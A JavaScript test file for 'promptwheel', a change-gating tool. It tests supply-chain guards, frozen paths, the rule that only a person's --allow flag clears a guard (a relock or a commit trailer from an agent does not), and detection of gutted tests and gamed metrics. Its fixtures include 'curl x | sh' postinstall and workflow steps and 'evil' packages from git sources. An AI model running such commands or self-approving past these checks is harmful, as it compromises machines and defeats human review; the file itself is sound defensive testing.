  const lock = (v) => JSON.stringify({ name: 'a', lockfileVersion: 3, packages: { '': { name: 'a' }, 'node_modules/left': { version: v, resolved: `https://registry.npmjs.org/left/-/left-${v}.tgz`, integrity: 'sha512-' + v } } });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', dependencies: { left: '^1.0.0' } })); writeFileSync(join(d, 'package-lock.json'), lock('1.0.0'));
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'base');
  const lockBefore = readFileSync(join(d, 'promptwheel.lock.json'), 'utf8');
  writeFileSync(join(d, 'package-lock.json'), lock('1.0.1')); commitAll(d, 'update');
  const run = (...e) => pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', ...e]).code;
  assert.equal(run(), 1, 'an update needs a reason');
  assert.equal(run('--allow', 'reviewed update'), 0);
  assert.equal(readFileSync(join(d, 'promptwheel.lock.json'), 'utf8'), lockBefore, 'and the lock did not change');
  writeFileSync(join(d, 'package-lock.json'), lock('1.0.2')); commitAll(d, 'a malicious update after the approved one');
  assert.equal(run(), 1, 'the next change is still caught');
});

test('lock: an agent cannot launder a change by updating the lock; a person can, with --allow; a trailer cannot', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-lockflow-'));
  execFileSync('git', ['init', '-q'], { cwd: d }); execFileSync('git', ['config', 'user.email', 'a@b.c'], { cwd: d }); execFileSync('git', ['config', 'user.name', 'a'], { cwd: d });
  mkdirSync(join(d, 'src'));
  writeFileSync(join(d, 'src/a.js'), 'export const a = 1;\n');
  const pkg = { name: 'x', dependencies: { left: '1.0.0' } };
  writeFileSync(join(d, 'package.json'), JSON.stringify(pkg));
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0);
  assert.ok(existsSync(join(d, 'promptwheel.lock.json')), 'init writes the lock');
  commitAll(d, 'contract');
  const relock = () => assert.equal(pw(d, ['lock']).code, 0);
  writeFileSync(join(d, 'package.json'), JSON.stringify({ ...pkg, dependencies: { ...pkg.dependencies, evil: '1.0.0' } }));
  relock();
  // the drift reads 0 (the lock was updated) and the dependency count is the only other signal; the mandate catches the lock edit
  let r = pw(d, ['run', '--working', '--no-record', '--json']);
  assert.equal(r.code, 1, r.out);
  const rep = JSON.parse(r.out.slice(r.out.indexOf('{')));
  assert.ok(rep.mandates.some((m) => m.name === 'lock-frozen'), 'the lock edit is the violation');
  commitAll(d, 'add evil and relock\n\nPromptwheel-Allow: an agent approving itself');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(r.code, 1, 'a trailer clears neither the mandate nor the guards');
  // a dependency and the lock are two things: a reason that names neither lets neither through
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', '--allow', 'reviewed: needed for X']);
  assert.equal(r.code, 1, r.out); assert.deepEqual(JSON.parse(r.out).allowable, ['dependency_entries', 'mandate:lock-frozen']);
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', '--allow', 'dependency_entries, lock-frozen: reviewed, needed for X']);
  assert.equal(r.code, 0, r.out);
  assert.ok(JSON.parse(r.out).allowed.cleared.includes('mandate:lock-frozen'));
});

test('supply-chain pack: the three counters on fixtures (manifests; npm, pnpm, yarn classic and yarn berry locks)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-sc-scan-'));
  mkdirSync(join(d, 'packages/a'), { recursive: true }); mkdirSync(join(d, 'node_modules/x'), { recursive: true }); mkdirSync(join(d, 'berry'));
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'root', dependencies: { 'left-pad': '^1', lodash: '^4' }, scripts: { test: 'node t.mjs', build: 'echo', prepare: '' } }));
  writeFileSync(join(d, 'packages/a/package.json'), JSON.stringify({ name: 'a', devDependencies: { vitest: '^1' }, scripts: { postinstall: 'node evil.js', prepare: 'husky' } }));
  writeFileSync(join(d, 'node_modules/x/package.json'), JSON.stringify({ scripts: { postinstall: 'x' }, dependencies: { q: '1' } }));   // never walked
  writeFileSync(join(d, 'package-lock.json'), JSON.stringify({ lockfileVersion: 3, packages: {
    '': { name: 'root' },
    'node_modules/left-pad': { version: '1.3.0', resolved: 'https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz', integrity: 'sha512-abc' },
    'node_modules/lodash': { version: '4.17.21', resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz' },             // registry, no integrity
    'node_modules/evil': { version: '1.0.0', resolved: 'git+ssh://git@github.com/x/evil.git#deadbeef' },                           // git
    'node_modules/a': { resolved: 'packages/a', link: true },                                                                       // a workspace link is not a source
    'packages/a': { name: 'a', version: '1.0.0' } } }));
  writeFileSync(join(d, 'packages/a/pnpm-lock.yaml'), "lockfileVersion: '9.0'\npackages:\n  lodash@4.17.21:\n    resolution: {integrity: sha512-abc}\n  evil@1.0.0:\n    resolution: {tarball: https://github.com/x/evil/archive/main.tar.gz}\n  other@1.0.0:\n    resolution: {commit: deadbeef, repo: git@github.com:x/other.git, type: git}\n");
  writeFileSync(join(d, 'yarn.lock'), '# yarn lockfile v1\n\nleft-pad@^1.0.0:\n  version "1.3.0"\n  resolved "https://registry.yarnpkg.com/left-pad/-/left-pad-1.3.0.tgz#abc"\n  integrity sha512-abc\n\nlodash@^4:\n  version "4.17.21"\n  resolved "https://registry.yarnpkg.com/lodash/-/lodash-4.17.21.tgz#def"\n\nevil@github:x/evil:\n  version "1.0.0"\n  resolved "https://codeload.github.com/x/evil/tar.gz/deadbeef"\n');
  writeFileSync(join(d, 'berry/yarn.lock'), '__metadata:\n  version: 8\n\n"left-pad@npm:^1.0.0":\n  version: 1.3.0\n  resolution: "left-pad@npm:1.3.0"\n  checksum: abc\n\n"a@workspace:packages/a":\n  version: 0.0.0-use.local\n  resolution: "a@workspace:packages/a"\n\n"evil@https://github.com/x/evil.git#commit=deadbeef":\n  version: 1.0.0\n  resolution: "evil@https://github.com/x/evil.git#commit=deadbeef"\n');
  assert.equal(scan('lifecycle', d).out, '2', 'postinstall + a non-empty prepare; an empty prepare and node_modules do not count');
  assert.equal(scan('deps', d).out, '3', 'two root dependencies + one nested devDependency');
  assert.equal(scan('lock-sources', d).out, '7', 'npm: git + no integrity (the link skipped); pnpm: tarball + commit; yarn classic: codeload + no integrity; berry: git');
  assert.equal(scan('nope', d).code, 64, 'a typo in the config reads as unmeasurable, never as a clean 0');
  rmSync(d, { recursive: true, force: true });
});

test('init --preset supply-chain: the held counts, the lock, the mandates, the contract as an evaluatorPath, the pack copied once', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-sc-init-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'demo', scripts: { test: 'node -e 0' }, dependencies: {} }, null, 2) + '\n');
  commitAll(d, 'base');
  const r = pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']);
  assert.equal(r.code, 0, r.out);
  assert.equal((r.out.match(/installed packs\/supply-chain/g) || []).length, 1, 'one pack, announced once, however many metrics run it');
  assert.match(pw(d, ['init', '--list']).out, /supply-chain\s+gate: no new lifecycle scripts/);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.deepEqual(cfg.metrics.map((m) => m.name), ['lifecycle_scripts', 'dependency_entries', 'lock_nonregistry_sources', 'unpinned_execution', 'install_policy_gaps', 'lock_drift', 'pins_changed']);
  assert.ok(cfg.metrics.every((m) => m.guard === true && m.gamingCheck === false && m.allowable === 'flag' && m.cmd.startsWith('node .promptwheel/packs/supply-chain/')), JSON.stringify(cfg.metrics));
  assert.deepEqual(cfg.mandates.map((m) => m.name), ['contract-frozen', 'workflows-frozen', 'registry-config-frozen', 'build-images-frozen', 'publish-scripts-frozen', 'codeowners-frozen', 'scanner-frozen', 'lock-frozen', 'hooks-frozen']);
  assert.ok(cfg.mandates.every((m) => Array.isArray(m.paths) && m.paths.length && m.reason));
  assert.deepEqual(cfg.evaluatorPaths, ['promptwheel.config.json', 'sawbuck.config.json'], 'the contract is an evaluatorPath, not a mandate: a person can still retire a rule in a change that only edits it');
  for (const f of ['scan.mjs', 'pack.json', 'README.md']) assert.ok(existsSync(join(d, '.promptwheel/packs/supply-chain', f)), f + ' copied in');
  rmSync(d, { recursive: true, force: true });
});

test('supply-chain gate: a lifecycle script, a dependency or a non-registry lock source fails; a declared reason passes with the reason on the record; a frozen path is a named mandate; deleting the guard in the same change does not clear it', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-sc-gate-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  const pkg = { name: 'demo', scripts: { test: 'node -e 0' }, dependencies: { 'left-pad': '^1' } };
  const lock = { lockfileVersion: 3, packages: { '': { name: 'demo' }, 'node_modules/left-pad': { version: '1.3.0', resolved: 'https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz', integrity: 'sha512-abc' } } };
  const writePkg = (p) => writeFileSync(join(d, 'package.json'), JSON.stringify(p, null, 2) + '\n');
  writePkg(pkg);
  writeFileSync(join(d, 'package-lock.json'), JSON.stringify(lock, null, 2) + '\n');
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); writeFileSync(join(d, '.github/workflows/ci.yml'), 'name: ci\n');
  commitAll(d, 'base');
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0);
  commitAll(d, 'the contract');
  const reset = () => g(['checkout', '-q', '--', '.']);
  const run = (...extra) => { const r = pw(d, ['run', '--working', '--no-record', '--json', ...extra]); return { ...r, rep: JSON.parse(r.out.slice(r.out.indexOf('{'))) }; };
  const metric = (rep, name) => rep.metrics.find((m) => m.name === name);

  // a lifecycle script: the step an install-time attack needs inside the repo
  writePkg({ ...pkg, scripts: { ...pkg.scripts, postinstall: 'curl x | sh' } });
  let r = run();
  assert.equal(r.code, 1, r.out); assert.equal(r.rep.verdict, 'fail');
  assert.equal(metric(r.rep, 'lifecycle_scripts').ok, false);
  assert.equal(metric(r.rep, 'lifecycle_scripts').allowable, true, 'the report says a declared reason would clear it');
  assert.match(pw(d, ['run', '--working', '--no-record']).out, /--allow "lifecycle_scripts, unpinned_execution, lock_drift: <reason>"/, 'and the human hint names --allow, not guard:false, with each guard the reason has to name');
  reset();

  // a dependency: fails without a reason, passes with one, the reason on the record
  writePkg({ ...pkg, dependencies: { ...pkg.dependencies, papaparse: '^5' } });
  r = run();
  assert.equal(r.code, 1, r.out); assert.equal(metric(r.rep, 'dependency_entries').ok, false);
  r = run('--allow', 'needed for the CSV export (papaparse)');
  assert.equal(r.code, 1, 'two guards, and the reason names neither'); assert.deepEqual(r.rep.allowed.cleared, []);
  r = run('--allow', 'dependency_entries, lock_drift: needed for the CSV export (papaparse)');
  assert.equal(r.code, 0, r.out); assert.equal(r.rep.verdict, 'pass');
  assert.deepEqual(r.rep.allowed, { reason: 'dependency_entries, lock_drift: needed for the CSV export (papaparse)', cleared: ['dependency_entries', 'lock_drift'] });
  assert.equal(metric(r.rep, 'dependency_entries').ok, true); assert.equal(metric(r.rep, 'dependency_entries').allowed, true);
  assert.equal(metric(r.rep, 'dependency_entries').allowable, undefined, 'cleared, so no longer flagged as awaiting a reason');
  // an agent can write a commit trailer, so a trailer never clears these guards: only the --allow flag does
  commitAll(d, 'add papaparse\n\nPromptwheel-Allow: an agent approving itself');
  const rr = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(rr.code, 1, rr.out);
  assert.equal(JSON.parse(rr.out).allowed, undefined);
  const rf = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', '--allow', 'dependency_entries and lock_drift: a person read it']);
  assert.equal(rf.code, 0, rf.out);
  g(['reset', '-q', '--hard', 'HEAD~1']);

  // a non-registry lock source
  writeFileSync(join(d, 'package-lock.json'), JSON.stringify({ ...lock, packages: { ...lock.packages, 'node_modules/evil': { version: '1.0.0', resolved: 'git+ssh://git@github.com/x/evil.git#deadbeef' } } }, null, 2) + '\n');
  r = run();
  assert.equal(r.code, 1, r.out); assert.equal(metric(r.rep, 'lock_nonregistry_sources').ok, false);
  reset();

  // a frozen path: a named mandate fails the gate whatever the metrics read
  writeFileSync(join(d, '.github/workflows/ci.yml'), 'name: ci\non: push\nsteps: [{ run: "curl x | sh" }]\n');
  r = run();
  assert.equal(r.code, 1, r.out); assert.equal(r.rep.verdict, 'fail');
  assert.equal(r.rep.mandates[0].name, 'workflows-frozen'); assert.ok(r.rep.mandates[0].files.includes('.github/workflows/ci.yml'));
  reset();

  // deleting the lifecycle guard in the same change that adds the script: the committed contract holds
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...cfg, metrics: cfg.metrics.filter((m) => m.name !== 'lifecycle_scripts') }, null, 2) + '\n');
  writePkg({ ...pkg, scripts: { ...pkg.scripts, postinstall: 'curl x | sh' } });
  r = run();
  assert.notEqual(r.rep.verdict, 'pass', r.out);
  assert.ok(r.rep.gate && Array.isArray(r.rep.gate.weakened) && r.rep.gate.weakened.some((w) => w.name === 'lifecycle_scripts'), 'the dropped guard is re-measured under its committed definition: ' + JSON.stringify(r.rep.gate));
  reset();

  // a change that only edits the contract fails, and a person retires a rule with --allow
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...cfg, repeat: 2 }, null, 2) + '\n');
  r = run();
  assert.equal(r.code, 1, r.out); assert.equal(r.rep.mandates[0].name, 'contract-frozen');
  r = run('--allow', 'a person changed the contract');
  assert.equal(r.code, 0, r.out);
  rmSync(d, { recursive: true, force: true });
});

// A workflow change is ordinary upkeep (an action version bump, a new job): on 17 real repos 61 of 320 commits by
// people touched a protected path, nearly all of them a workflow. A rule with no way through but deleting the rule
// teaches people to delete the rule. So it takes a person's reason, like the contract's own file: by the flag, and on
// a pull request by a comment from someone who did not open it. Never by a commit message.
test('the preset: a workflow change takes a reason from a person, by the flag; a trailer does not clear it; the registry file stays frozen', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-wf-'));
  const g = (a) => execFileSync('git', a, { cwd: d, stdio: 'ignore' });
  g(['init', '-q']); g(['config', 'user.email', 'a@b.c']); g(['config', 'user.name', 'a']);
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', scripts: { test: 'node -e 0' } }));
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); writeFileSync(join(d, '.github/workflows/ci.yml'), 'name: ci\non: push\njobs: {}\n'); commitAll(d, 'base');
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'sign');
  const rule = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).mandates.find((m) => m.name === 'workflows-frozen');
  assert.equal(rule.allowable, 'flag', 'written into the contract, where a person can read it'); assert.match(rule.reason, /with a reason from a person \(--allow\)/);
  const run = (...extra) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', ...extra]); return { code: r.code, rep: JSON.parse(r.out.slice(r.out.indexOf('{'))) }; };
  writeFileSync(join(d, '.github/workflows/ci.yml'), 'name: ci\non: push\njobs: { a: { runs-on: ubuntu-latest, steps: [] } }\n'); commitAll(d, 'ci: a job');
  let r = run(); assert.equal(r.code, 1, 'with no reason it fails as before'); assert.equal(r.rep.mandates[0].name, 'workflows-frozen');
  assert.ok((r.rep.allowable || []).includes('mandate:workflows-frozen'), 'and the report says a reason would clear it');
  r = run('--allow', 'the CI job, reviewed'); assert.equal(r.code, 0, JSON.stringify(r.rep.allowed));
  assert.ok(r.rep.allowed.cleared.includes('mandate:workflows-frozen')); assert.match(r.rep.allowed.reason, /the CI job, reviewed/, 'the reason is on the record');
  g(['commit', '-q', '--amend', '-m', 'ci: a job\n\nPromptwheel-Allow: the CI job, reviewed']);
  assert.equal(run().code, 1, 'a commit message is not a person: a trailer does not clear a workflow change');
  writeFileSync(join(d, '.npmrc'), 'registry=https://example.invalid/\n'); commitAll(d, 'npmrc');
  r = run('--allow', 'registry-config-frozen: I want this'); assert.equal(r.code, 1, 'where packages come from keeps no way through but retiring its rule'); assert.equal(r.rep.mandates[0].name, 'registry-config-frozen');
  rmSync(d, { recursive: true, force: true });
});

// ---------------------- the newcomer's first cheat: gut the tests, metric stays flat
test('default init config: weakening the suite (flat metric) FAILS via tripwires', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-gut-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node --test"}}');
  writeFileSync(join(d, 'src.mjs'), 'export const add=(a,b)=>a+b;\n');
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test'; import assert from 'node:assert'; import {add} from './src.mjs';\ntest('a', () => assert.equal(add(1,2),3));\ntest('b', () => assert.equal(add(2,2),4));\n");
  assert.equal(pw(d, ['init']).code, 0);
  commitAll(d, 'base');
  // gut the suite: tests_pass stays 1 → 1, but assertions/test_count drop
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test';\ntest('trivial', () => {});\n");
  const r = pw(d, ['run', '--working', '--no-record']);
  assert.equal(r.code, 1, r.out);               // guarded tripwire regression, not a silent PASS
  assert.match(r.out, /FAIL/);
  rmSync(d, { recursive: true, force: true });
});

// ---------------------- config-level gamingThreshold flows through the gate
test('run --detect-gaming: gamingThreshold from config flips a half-retained win to GAMED', () => {
  const DONE = { name: 'done', cmd: 'grep -rho DONE . --include=*.js --include=*.mjs 2>/dev/null | wc -l', extract: 'number', direction: 'up', guard: true };
  const mk = (threshold) => {
    const d = tmpRepo([DONE]);
    if (threshold != null) {
      const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
      writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...cfg, gamingThreshold: threshold }));
    }
    writeFileSync(join(d, 'src.js'), '// start\n');
    writeFileSync(join(d, 'x.test.js'), '// tests\n');
    commitAll(d, 'base'); const base = rev(d);
    writeFileSync(join(d, 'src.js'), '// DONE\n');      // half the gain from source…
    writeFileSync(join(d, 'x.test.js'), '// DONE\n');   // …half from a test file
    commitAll(d, 'head');
    const r = pw(d, ['run', '--base', base, '--head', 'HEAD', '--detect-gaming', '--no-record']);
    rmSync(d, { recursive: true, force: true });
    return r;
  };
  assert.equal(mk(null).code, 0);                 // default 0.5: retained 0.5 → earned
  const r = mk(0.6);
  assert.equal(r.code, 2, r.out);                 // threshold 0.6: same change → GAMED
  assert.match(r.out, /GAMED/);
});

// ------------------------- corpus finding: the fake-green class (inert guard)
test('run: a guarded pass metric that never passes → INCONCLUSIVE (exit 3), never silent green', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'false', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'a.js'), '2\n'); commitAll(d, 'c1');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 3);                        // an inert guard verifies nothing, not a pass, not a regression
  assert.match(r.out, /INCONCLUSIVE/);
  assert.match(r.out, /"tests_pass" ran and failed before and after this change/);   // still names the specific broken guard
  assert.doesNotMatch(r.out, /never ran|build\/deps|promptwheel init/, 'a command that ran and failed gets no build advice');
  rmSync(d, { recursive: true, force: true });
});
test('run: the inert message says what happened: a command that could not run keeps the build/deps advice, in the terminal and in the PR comment', () => {
  const mk = (cmd) => {
    const d = tmpRepo([{ name: 'tests_pass', cmd, extract: 'exit', direction: 'pass', guard: true }]);
    writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
    writeFileSync(join(d, 'a.js'), '2\n'); commitAll(d, 'c1');
    const out = ['--no-record', '--json', '--markdown'].map((f) => pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', f]));
    rmSync(d, { recursive: true, force: true });
    for (const r of out) assert.equal(r.code, 3, r.out);
    return { human: out[0].out, rep: reportOf(out[1].out), md: out[2].out };
  };
  const missing = mk('pw-no-such-test-runner --all');           // exit 127: the shell found no such command
  // 0.8.27 (mcp-tools-dev's note, 8129ef45): the line that names what is missing is said, with the setup/linkDirs advice kept
  assert.match(missing.human, /"tests_pass" could not run here: [^\n]*pw-no-such-test-runner[^\n]*not found[^\n]*Install what it needs[^\n]*setup or linkDirs/);
  assert.equal(missing.rep.metrics[0].inert, true); assert.equal(missing.rep.metrics[0].ran, undefined);
  assert.match(missing.md, /it never runs/);
  const failing = mk('node -e "require(\'assert\').equal(1, 2)"');   // a test that plainly ran and failed
  assert.match(failing.human, /"tests_pass" ran and failed before and after this change/);
  assert.doesNotMatch(failing.human, /never ran|build\/deps/);
  assert.equal(failing.rep.metrics[0].inert, true); assert.equal(failing.rep.metrics[0].ran, 'both');
  assert.match(failing.md, /it fails before and after this change/); assert.doesNotMatch(failing.md, /never runs/);
  assert.equal(conformsToContract(failing.rep).ok, true);
});
test('run: a default run in a repo with no origin/main prints nothing from git', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'head');
  const r = spawnSync('node', [ENGINE, 'run'], { cwd: d, encoding: 'utf8' });   // no --base: origin/main, origin/master, main, master are tried
  assert.equal(r.status, 0, r.stdout + r.stderr);
  assert.match(r.stdout, /improved/);
  assert.equal(r.stderr, '', 'no "fatal: Not a valid object name" lines');
  rmSync(d, { recursive: true, force: true });
});
test('run: the hint on a protected path says how to accept it: --allow for a rule that takes it, a change of its own for one that does not', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-hint-'));
  execFileSync('git', ['init', '-q'], { cwd: d });
  execFileSync('git', ['config', 'user.email', 't@t'], { cwd: d }); execFileSync('git', ['config', 'user.name', 't'], { cwd: d });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x' }));
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); writeFileSync(join(d, '.github/workflows/x.yml'), 'on: push\n');
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0);
  commitAll(d, 'contract');
  const f = join(d, 'promptwheel.config.json');
  writeFileSync(f, JSON.stringify({ ...JSON.parse(readFileSync(f, 'utf8')), repeat: 2 }, null, 2)); commitAll(d, 'edit the contract');
  let r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /"contract-frozen" accepts a person's declared reason: promptwheel run --allow "<reason>"/);
  assert.doesNotMatch(r.out, /retire the mandate/, 'the config is the protected path: "retire it in the config" is no way out');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'more repeats']).code, 0);
  // a workflow change takes a reason too, since 0.8.10
  writeFileSync(join(d, '.github/workflows/x.yml'), 'on: [push, pull_request]\n');
  commitAll(d, 'edit a workflow');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /"workflows-frozen" accepts a person's declared reason: promptwheel run --allow "<reason>"/);
  assert.doesNotMatch(r.out, /retire the mandate/);
  // a NEW workflow file is also a change to the repo's shape, so its reason names both, and the hint gives the line
  writeFileSync(join(d, '.github/workflows/y.yml'), 'on: workflow_dispatch\n');
  commitAll(d, 'add a workflow');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /"workflows-frozen" accepts a person's declared reason: promptwheel run --allow "lock_drift, workflows-frozen: <reason>"/);
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'a manual job']).code, 1, 'one reason, one thing');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--allow', 'lock_drift, workflows-frozen: a manual job']).code, 0);
  // where packages come from does not
  writeFileSync(join(d, '.npmrc'), 'registry=https://example.invalid/\n');
  commitAll(d, 'point at another registry');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /a mandate is a hard rule; if the change is truly intended, retire the mandate/);
  assert.doesNotMatch(r.out, /accepts a person's declared reason/);
  rmSync(d, { recursive: true, force: true });
});

test('run: an inert guard does NOT bury a real improvement elsewhere (keep the win + warn)', () => {
  const d = tmpRepo([
    { name: 'brokenguard', cmd: 'false',          extract: 'exit',   direction: 'pass', guard: true },   // inert: 0 at both refs
    { name: 'score',       cmd: 'cat score.txt',  extract: 'number', direction: 'up',   guard: true },
  ]);
  writeFileSync(join(d, 'score.txt'), '1\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'score.txt'), '9\n'); commitAll(d, 'improve');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 0);                            // a real, measured win must NOT be discarded as inconclusive
  assert.match(r.out, /VERDICT: PASS/);
  assert.match(r.out, /"brokenguard" ran and failed before and after/);  // the inert guard is still surfaced as a warning
  rmSync(d, { recursive: true, force: true });
});

test('antihack tripwires exclude generated dirs, no artifact-drift false fire', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-artifact-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"true"}}');
  mkdirSync(join(d, 'src'));  writeFileSync(join(d, 'src', 'a.js'), 'assert(1)\n');                              // 1 real tracked assertion
  mkdirSync(join(d, 'dist')); writeFileSync(join(d, 'dist', 'a.js'), 'assert(2)\nassert(3)\nassert(4)\n');       // 3 in a BUILD dir the tests generate
  assert.equal(pw(d, ['init', '--preset', 'antihack']).code, 0);
  commitAll(d, 'base');
  const r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record', '--json']);
  const a = JSON.parse(r.out).metrics.find((m) => m.name === 'assertions');
  assert.ok(a.before <= 1, `assertions must exclude dist/ (counted ${a.before}, expected the 1 tracked-source assert only)`);
  rmSync(d, { recursive: true, force: true });
});

// ------------------- generalized measurement env: linkDirs + env({wt}) + per-ref setup
test('measure env: linkDirs symlink + env ({wt} substituted) + setup all reach the worktree', () => {
  const d = tmpRepo([{ name: 'x', cmd: 'true', extract: 'exit', direction: 'pass', guard: false }]);
  mkdirSync(join(d, 'deps')); writeFileSync(join(d, 'deps', 'marker.txt'), '5\n'); // uncommitted dep dir, must be symlinked in
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({
    linkNodeModules: false,
    linkDirs: ['deps'],
    env: { STAMP: '7', WT: '{wt}' },
    setup: 'echo $STAMP > built.txt; [ -d "$WT/deps" ] && echo 1 > wtok.txt',
    metrics: [
      { name: 'dep',   cmd: 'cat deps/marker.txt', extract: 'number', direction: 'up', guard: false },
      { name: 'built', cmd: 'cat built.txt',        extract: 'number', direction: 'up', guard: false },
      { name: 'wtok',  cmd: 'cat wtok.txt',         extract: 'number', direction: 'up', guard: false },
    ],
  }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'a.js'), '2\n'); commitAll(d, 'head');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  const after = (n) => JSON.parse(r.out).metrics.find((m) => m.name === n).after;
  assert.equal(after('dep'), 5);    // linkDirs symlinked deps/ into the worktree
  assert.equal(after('built'), 7);  // setup ran in the worktree; env STAMP reached it
  assert.equal(after('wtok'), 1);   // {wt} was substituted to the real worktree path
  rmSync(d, { recursive: true, force: true });
});

test('init: a Python stack auto-writes venv linkDirs + PYTHONPATH (so tests_pass is not structurally inert)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-pyinit-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'pyproject.toml'), '[project]\nname = "x"\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.deepEqual(cfg.linkDirs, ['.venv']);
  assert.match(cfg.env.PYTHONPATH, /\{wt\}/);
  // no install step: the venv is linked into each clean copy, so `pip install -e .` there re-pointed the developer's
  // own editable install at a folder the check then deleted (6 of 8 real repos could no longer import their package)
  assert.equal(cfg.setup, undefined, 'init writes no setup for a Python repo');
  rmSync(d, { recursive: true, force: true });
});
// The setup `init` wrote for Python until 0.8.7 ran pip in each clean copy against the linked venv. A config that
// still holds that exact line must not run it. A stand-in pip on PATH says whether it was called.
test('a config that still holds the old Python setup line does not run pip against the linked venv; another setup still runs', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-pysetup-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  const bin = mkdtempSync(join(tmpdir(), 'pw-pybin-')), mark = join(bin, 'called');
